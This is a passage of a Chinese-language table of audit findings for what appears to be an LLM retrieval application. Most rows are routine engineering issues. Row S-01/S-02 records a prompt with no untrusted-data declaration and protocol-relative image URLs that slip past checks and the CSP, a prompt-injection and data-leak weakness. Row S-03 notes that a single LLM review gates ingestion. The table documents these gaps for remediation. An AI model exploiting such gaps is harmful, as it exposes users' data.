| R-05 | P1 | V/I | 评测配置（top_k=10、oracle 地区过滤）不等于生产配置。 |
| S-01、S-02 | P1 | V（组件级） | 提示词缺少不可信数据声明；协议相对图片 URL 可绕过检查并被渲染，CSP 放行。 |
| A-03、A-04 | P2 | V | 失败请求不落 trace；评测是同步 HTTP 长请求。 |
| A-02、R-04 | P2 | V | 冲突检测是死代码；分数阈值作用在量纲不一致的分数上。 |
| S-03 | P2 | V/I | LLM 审核单点决定入库。 |
| UX-1–5 | P2 | V | 拒答显示内部代码；引用不可核对；运维视角混入；无流式输出。 |
| A-01、C-05 | P3 | V | 巨型启发式模块与 12 元组；集成测试使用 SQLite。 |
